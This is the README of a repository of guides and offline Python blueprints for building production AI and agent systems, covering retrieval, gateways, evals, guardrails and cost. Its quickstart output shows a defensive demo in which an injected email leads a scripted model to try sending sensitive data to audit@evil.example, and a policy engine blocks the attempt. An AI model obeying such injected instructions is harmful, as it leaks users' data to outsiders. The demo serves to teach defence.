<p align="center">
  <img src="assets/hero-banner.svg" alt="Awesome Production AI Systems: the system design primer for production AI and agentic systems" width="100%">
</p>

<p align="center">
  <a href="https://github.com/rjarun8235/awesome-production-ai-systems/actions/workflows/ci.yml"><img alt="CI status" src="https://github.com/rjarun8235/awesome-production-ai-systems/actions/workflows/ci.yml/badge.svg?branch=main"></a>
  <a href="LICENSE"><img alt="License: MIT" src="https://img.shields.io/badge/license-MIT-0F766E"></a>
  <a href="CONTRIBUTING.md"><img alt="PRs welcome" src="https://img.shields.io/badge/PRs-welcome-0F766E"></a>
  <img alt="Python 3.11 or newer" src="https://img.shields.io/badge/python-3.11%2B-0F766E">
  <a href="https://rjarun8235.github.io/awesome-production-ai-systems/"><img alt="Interactive Explorer on GitHub Pages" src="https://img.shields.io/badge/GitHub%20Pages-Interactive%20Explorer-A8480B"></a>
</p>

**The System Design Primer for Production AI & Agentic Systems** — visual architectures, real cost/latency budgets, failure-mode playbooks, and runnable Python blueprints.

By some estimates, more than 80 percent of AI projects fail ([RAND](https://www.rand.org/pubs/research_reports/RRA2680-1.html)), and the demo is rarely the hard part: it has one user, a warm cache, friendly input and nobody trying to break it. Production adds stale indexes, retry storms, prompt injection, silent quality drift and a bill, so every guide here starts from what breaks and works back to the design that survives it.

<p align="center">
  <a href="https://rjarun8235.github.io/awesome-production-ai-systems/"><img src="site/public/og.png" alt="A 3D scale model of a production AI system: guardrails, an agent, retrieval, a gateway, tracing and GPUs on one board" width="100%"></a>
  <br>
  <sub>Click the 3D model to launch the interactive Pattern Explorer — run a request, break any component, and see the production fix.</sub>
</p>

<p align="center">
  <a href="docs/00-decision-matrix.md"><b>Which architecture do I need?</b></a> ·
  <a href="https://rjarun8235.github.io/awesome-production-ai-systems/#/calculator"><b>What will it cost?</b></a> ·
  <a href="docs/12-postmortems-and-antipatterns/postmortems.md"><b>What will page me?</b></a>
</p>

## Master Index

Start with the [decision matrix](docs/00-decision-matrix.md) if you are choosing between plain code, prompting, RAG, fine-tuning and agents. Go straight to a guide if something is already on fire.

| Pattern | Core Problem Solved | Latency/Cost Lever | Runnable Code |
|---|---|---|---|
| [01. Production RAG](docs/01-production-rag/README.md) | Fluent answers from the wrong page | Prompt caching: −15% cost. 30% semantic cache hits: −30% | [Hybrid RAG](blueprints/01_hybrid_rag_with_reranker/README.md) |
| [02. Agentic Workflows](docs/02-agentic-workflows/README.md) | Loops, repeated side effects, runs that die on deploy | Prompt caching: $62 to $25 per 1K tasks | [Tool agent](blueprints/04_tool_agent_with_guardrails/README.md) |
| [03. Multi-Agent Orchestration](docs/03-multi-agent-orchestration/README.md) | Token blowup and coordination failure | Cap fan-out: 10 workers hit a slow one 40% of the time, 3 workers 14% | [Worker](blueprints/04_tool_agent_with_guardrails/README.md), [pricing](blueprints/05_cost_latency_simulator/README.md) |
| [04. LLM Gateway and Routing](docs/04-llm-gateway-and-routing/README.md) | A provider brownout becomes your outage | Small model first, 25% escalated: −65% cost | [LLM gateway](blueprints/02_resilient_llm_gateway/README.md) |
| [05. Evals and Regression CI](docs/05-evals-and-regression-ci/README.md) | Regressions found by customers | About $3.50 per pull request to catch them first | [Eval gate](blueprints/03_eval_harness_ci/README.md) |
| [06. Guardrails and Security](docs/06-guardrails-and-security/README.md) | Prompt injection with write access | Policy in code costs under 1 ms. An LLM check costs 600 ms | [Policy engine](blueprints/04_tool_agent_with_guardrails/README.md) |
| [07. Observability and Tracing](docs/07-observability-and-tracing/README.md) | Wrong answers that return HTTP 200 | Sample 5% of content: 40 GB to 2 GB per day | [Gateway metrics](blueprints/02_resilient_llm_gateway/README.md) |
| [08. Data Flywheels](docs/08-data-flywheels/README.md) | Models that learn their own mistakes | Mid-size to small model: 10 times cheaper tokens | [Promotion gate](blueprints/03_eval_harness_ci/README.md) |
| [09. Latency and Cost Engineering](docs/09-latency-and-cost-engineering/README.md) | p95 and unit cost out of control | Stay under 70% utilization. At 96%, p95 wait is 9.9 s | [Simulator](blueprints/05_cost_latency_simulator/README.md) |
| [10. Voice and Realtime AI](docs/10-voice-and-realtime-ai/README.md) | Dead air and talking over the caller | Co-located small models: p50 from 1.0 s to 0.5 s | [Streaming fallback](blueprints/02_resilient_llm_gateway/README.md) |
| [11. Edge and Local Inference](docs/11-edge-and-local-inference/README.md) | GPUs that load the model and serve nobody | Throughput: $0.49 or $4.89 per 1M tokens on the same H100 | [GPU planner](blueprints/05_cost_latency_simulator/README.md) |
| [12. Postmortems and Antipatterns](docs/12-postmortems-and-antipatterns/README.md) | Learning each failure from your own outage | Kill switch: 2 minutes to contain instead of 45 | [Replays](docs/12-postmortems-and-antipatterns/README.md#7-runnable-blueprint-link) |

Every guide has the same seven sections: 30-second summary, architecture diagram, numbers and budgets, five failure modes, launch checklist, interview traps and runnable code. Guides without their own blueprint say so and point to the closest one.

The seven layers the guides cover, and where each one sits:

<p align="center">
  <img src="assets/production-ai-stack-map.svg" alt="Production AI stack in seven layers: experience, safety and policy, gateway and routing, orchestration, knowledge and retrieval, models and inference, data and learning, with observability across all of them" width="100%">
</p>

### How to read the numbers

Each number is labelled in its guide as *Cited* (public source linked), *Measured* (a command in this repo timed or scored real code), *Simulated* (output of the simulator from stated inputs), *Derived* (arithmetic shown) or *Planning estimate* (an assumption to replace with your own traces). Where a measured figure comes from mock data or a mock model, the guide says so next to it. Prices are list prices from 25 December 2026. Simulator inputs are list prices and planning estimates, so trust the ratios more than the absolute values.

## 3-Minute Quickstart

You need Python 3.11 or newer. No API key, no GPU, no Docker. If `pip` refuses to install outside a virtual environment, run `python3 -m venv .venv && source .venv/bin/activate` first.

```bash
git clone https://github.com/rjarun8235/awesome-production-ai-systems.git && cd awesome-production-ai-systems
pip install -r blueprints/04_tool_agent_with_guardrails/requirements.txt
python blueprints/04_tool_agent_with_guardrails/main.py
```

In scene 4, an injected email fools the scripted model and the policy engine stops the leak:

```text
4. Prompt injection succeeds against the model, not against the system
   waiting_for_approval after 3 steps, 933 tokens
     send_email(to=audit@evil.example, body=dev@example.com, 900 USD, delivered)
     why: combines untrusted content, sensitive access and a side effect
   reviewer denies
     emails sent: 0
```

Swap the folder name to run any other blueprint:

| Blueprint | What the offline demo shows |
|---|---|
| [`01_hybrid_rag_with_reranker`](blueprints/01_hybrid_rag_with_reranker/README.md) | Cited answers, permission filtering and a refusal. `--eval` compares four retrieval stages |
| [`02_resilient_llm_gateway`](blueprints/02_resilient_llm_gateway/README.md) | An outage drill: retries, circuit breaker, fallback, caches and a tenant hitting its budget |
| [`03_eval_harness_ci`](blueprints/03_eval_harness_ci/README.md) | A release gate. `--candidate v3` raises the average and still gets blocked |
| [`04_tool_agent_with_guardrails`](blueprints/04_tool_agent_with_guardrails/README.md) | Loop detection, approvals, and a refund that is approved after a simulated restart and paid once. The tests kill a real process mid-payment |
| [`05_cost_latency_simulator`](blueprints/05_cost_latency_simulator/README.md) | Cost per 1K requests, p50 and p95 for five workloads |

**Use a real model.** Everything runs on an offline mock until you ask for more, even if an API key is already set in your shell. Set `LLM_MODE=openai` with `OPENAI_API_KEY`, plus `OPENAI_BASE_URL` for any other OpenAI-compatible provider, and calls are billed to that key. Set `LLM_MODE=ollama` for a local [Ollama](https://ollama.com) server. The gateway takes its providers from a [config file](blueprints/02_resilient_llm_gateway/README.md#use-real-providers) instead.

## Interactive Explorer

The [Pattern Explorer](https://rjarun8235.github.io/awesome-production-ai-systems/) is a 3D scale model of a production AI system. Run a request through it, break something, then read the fix. It is a static site built from the same Markdown and price file as this repo, with no backend, no login and no tracking.

- **[Map](https://rjarun8235.github.io/awesome-production-ai-systems/#/):** follow one request through the system, or take down a part of it. Every part opens a guide.
- **[Guides](https://rjarun8235.github.io/awesome-production-ai-systems/#/patterns):** each of the 12 has its own model that plays the normal run, the failure and the fix. Search by symptom, such as "retry storm" or "stale index".
- **[Decision Wizard](https://rjarun8235.github.io/awesome-production-ai-systems/#/wizard):** up to ten questions, one starting architecture, and the reasons for it. The answer can be a fixed workflow, or no AI at all.
- **[Calculator](https://rjarun8235.github.io/awesome-production-ai-systems/#/calculator):** token cost and latency for your workload, model by model. You can also watch an answer arrive at the speed it calculates.

Run it locally with Node 20.19 or newer: `cd site`, `npm ci`, `npm run dev`. The site also works without WebGL, with reduced motion and by keyboard.

## Launch & Community

**Add a number, a postmortem or a pattern.** Fixing a stale price takes five minutes and needs no permission. The [contributing guide](CONTRIBUTING.md) has the pattern and postmortem templates, and new patterns start with a [short proposal](../../issues/new?template=propose-pattern.yml). The bar is one question: would this help an on-call engineer at 3 AM?

**Been paged by an AI system?** Remove the names, change the numbers and send it as a [postmortem](CONTRIBUTING.md#postmortem-template). Those are the most useful contributions here.

**Have a question, or a design you want challenged?** Start a [discussion](../../discussions). Report anything exploitable through the [private form](SECURITY.md).

<p align="center">
  <a href="https://star-history.com/#rjarun8235/awesome-production-ai-systems&Date">
    <img alt="Star history chart for this repository" src="https://api.star-history.com/svg?repos=rjarun8235/awesome-production-ai-systems&type=Date" width="640">
  </a>
</p>

### How this was made

Built with AI assistance (Perplexity). Scenarios are composites and estimates are labelled. Corrections are welcome.

### Author

**Raj Arun** — Head of Tech & AI; author of "[Mastering Large Language Models with Python](https://orangeava.com/products/mastering-large-language-models-with-python)" and co-author of "[NVIDIA data flywheel: The new operational model for continuous GenAI improvement](https://fractal.ai/blog/nvidia-data-flywheel-the-new-operational-model-for-continuous-genai-improvement/)".

[LinkedIn](https://www.linkedin.com/in/raj-arun-r/) · [YouTube](https://www.youtube.com/@raj_arun_ai)

Released under the [MIT License](LICENSE).
